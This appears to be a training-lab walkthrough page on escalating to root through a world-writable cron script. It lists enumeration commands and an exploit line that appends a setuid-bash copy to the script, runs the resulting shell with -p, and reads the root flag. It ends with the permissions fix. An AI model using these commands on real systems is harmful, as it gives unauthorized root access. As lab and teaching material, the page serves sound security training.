# C02 · Station A — writable cron script · ★☆☆☆

> [[Chapter-02-Overview]] · Next: [[C02-Station-B-Writable-Sourced-Config]]
> Host: `target-cron` · file: `/opt/maint/rotate.sh`

Root runs this script every minute. You can edit it.

## Spot it

```bash
ls -la /etc/cron.d
cat /etc/cron.d/rtr-rotate
ls -l /opt/maint/rotate.sh
```

The cron line is `* * * * * root /opt/maint/rotate.sh`. The script is mode `0777`.

## Do it

```bash
echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /opt/maint/rotate.sh
```

Wait up to a minute, then:

```bash
ls -l /tmp/rootbash
/tmp/rootbash -p
cat /root/flag.txt
```

Append. Do not delete the rest of the script. The job's shell exits when the minute's work is done, so you come back to `/tmp/rootbash`. `-p` keeps root.

## Why

Cron runs the script as root. Mode `0777` means your line is now part of that script.

## Fix

`chmod 755 /opt/maint/rotate.sh` and `chown root:root`. Root should be the only writer.
